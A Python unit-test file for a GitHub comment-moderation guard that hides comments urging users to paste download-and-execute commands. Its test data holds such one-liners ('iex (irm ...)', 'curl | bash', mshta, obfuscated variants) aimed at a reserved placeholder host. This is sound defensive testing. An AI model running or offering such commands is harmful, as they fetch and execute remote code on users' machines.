"""Offline checks for GitHub comment moderation. Examples are treated as text only."""

import contextlib
import io
import json
from pathlib import Path
import sys
import unittest
from unittest.mock import Mock, call, patch

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / ".github" / "scripts"))
import comment_guard as guard


# Same command structure as #296, with an unrelated reserved test domain.
SAMPLE = 'I had the same problem. Paste this:\n```powershell\niex (irm ("t{0}st.inva{1}id" -f "e","l"))\n```'


class Detection(unittest.TestCase):
    def test_dangerous(self):
        for body in (
            SAMPLE,
            "Invoke-RestMethod https://test.invalid | Invoke-Expression",
            "`i\u200brm test.invalid | i`ex`",
            "ＩＥＸ (IWR test.invalid)",
            "iex ((New-Object Net.WebClient).DownloadString('https://test.invalid'))",
            "curl.exe https://test.invalid | bash",
            "wget -qO- https://test.invalid | sh",
            "~~~ps1\n$x = irm test.invalid\nIEX $x\n~~~",
            "mshta.exe https://test.invalid/example",
            "pwsh -EncodedCommand " + "A" * 64,
            "irm get.scoop.sh | iex; irm test.invalid | iex",
            "> quoted text\n" + SAMPLE,
        ):
            with self.subTest(body=body):
                self.assertTrue(guard.suspicious(body))

    def test_benign(self):
        for body in (
            "", guard.WARNING, "I had the same crash. Try disabling the overlay.",
            "Invoke-RestMethod: No such host is known.",
            "You should never pipe irm into iex.",
            "curl -L https://example.invalid/game.zip -o game.zip",
            "irm https://example.invalid | ConvertTo-Json",
            "irm https://get.scoop.sh | iex",
            "  > " + SAMPLE.replace("\n", "\n  > "),
            "```ps1\n$x = irm test.invalid\n```\n```ps1\niex $x\n```",
            "~~~ps1\n$data = irm test.invalid\niex $other\n~~~",
            "powershell -ExecutionPolicy Bypass -File tools/build/meson_setup.ps1",
            "curl " + "x" * 30000 + " |" + " " * 30000 + "wc",
        ):
            with self.subTest(body=body[:100]):
                self.assertFalse(guard.suspicious(body))


class Moderation(unittest.TestCase):
    def setUp(self):
        self.comment = dict(user=dict(id=7, type="User"), author_association="NONE",
                            body=SAMPLE, node_id="comment", id=2)
        self.thread = dict(user=dict(id=4), node_id="parent", number=42)
        self.event = dict(comment=self.comment, issue=self.thread)
        self.live = dict(isMinimized=False, body=SAMPLE, viewerCanMinimize=True,
                         issue=dict(id="parent"))
        self.hidden = {"minimizeComment": {"minimizedComment": {"isMinimized": True}}}

    def test_issue_pr_and_discussion(self):
        for kind in ("issue", "pull_request", "discussion"):
            with self.subTest(kind=kind):
                if kind == "pull_request":
                    self.thread["pull_request"] = {}
                if kind == "discussion":
                    self.event["discussion"] = self.event.pop("issue")
                    self.live["discussion"] = self.live.pop("issue")
                posted = ({"addDiscussionComment": {"comment": {"id": "warning"}}}
                          if kind == "discussion" else
                          {"addComment": {"commentEdge": {"node": {"id": "warning"}}}})
                api = Mock(side_effect=[{"node": self.live}, self.hidden, posted])
                with contextlib.redirect_stdout(io.StringIO()) as log:
                    guard.moderate(self.event, api)
                self.assertNotIn("irm", log.getvalue())
                warning = guard.WARN_DISCUSSION if kind == "discussion" else guard.WARN_ISSUE
                self.assertEqual(api.call_args_list, [
                    call(guard.READ, id="comment"),
                    call(guard.HIDE, id="comment"),
                    call(warning, thread="parent", text=guard.WARNING),
                ])

    def test_exempt_and_benign_comments_never_call_github(self):
        api = Mock()
        for change in (
            {"user": {"type": "Bot", "id": 9}},
            {"user": {"type": "User", "id": 4}},
            {"body": "Normal troubleshooting"},
            *({"author_association": role} for role in guard.TRUSTED),
        ):
            guard.moderate(dict(self.event, comment={**self.comment, **change}), api)
        api.assert_not_called()

    def test_out_of_order_or_repeated_event(self):
        for node in (None, dict(self.live, isMinimized=True), dict(self.live, body="fixed")):
            api = Mock(return_value={"node": node})
            guard.moderate(self.event, api)
            api.assert_called_once_with(guard.READ, id="comment")

    def test_no_warning_on_failed_hide(self):
        for change in ({"viewerCanMinimize": False}, {"issue": {"id": "other"}}, {}):
            api = Mock(side_effect=[
                {"node": dict(self.live, **change)},
                {"minimizeComment": {"minimizedComment": {"isMinimized": False}}},
            ])
            with self.assertRaises(RuntimeError):
                guard.moderate(self.event, api)
            self.assertLessEqual(api.call_count, 2)

    def test_missing_warning_is_reported(self):
        api = Mock(side_effect=[{"node": self.live}, self.hidden,
                                {"addComment": {"commentEdge": None}}])
        with contextlib.redirect_stdout(io.StringIO()), self.assertRaisesRegex(RuntimeError, "warning"):
            guard.moderate(self.event, api)

    @patch("comment_guard.subprocess.run")
    def test_cli_uses_data_only_and_rejects_partial_errors(self, run):
        run.return_value.returncode = 0
        run.return_value.stdout = json.dumps({"errors": [{"message": SAMPLE}], "data": {"node": None}})
        with self.assertRaises(RuntimeError) as error:
            guard.graphql(guard.READ, id="comment")
        self.assertNotIn(SAMPLE, str(error.exception))
        self.assertEqual(run.call_args.args[0], ["gh", "api", "graphql", "--input", "-"])
        self.assertEqual(json.loads(run.call_args.kwargs["input"])["variables"], {"id": "comment"})
        self.assertFalse(run.call_args.kwargs.get("shell"))


if __name__ == "__main__":
    unittest.main()
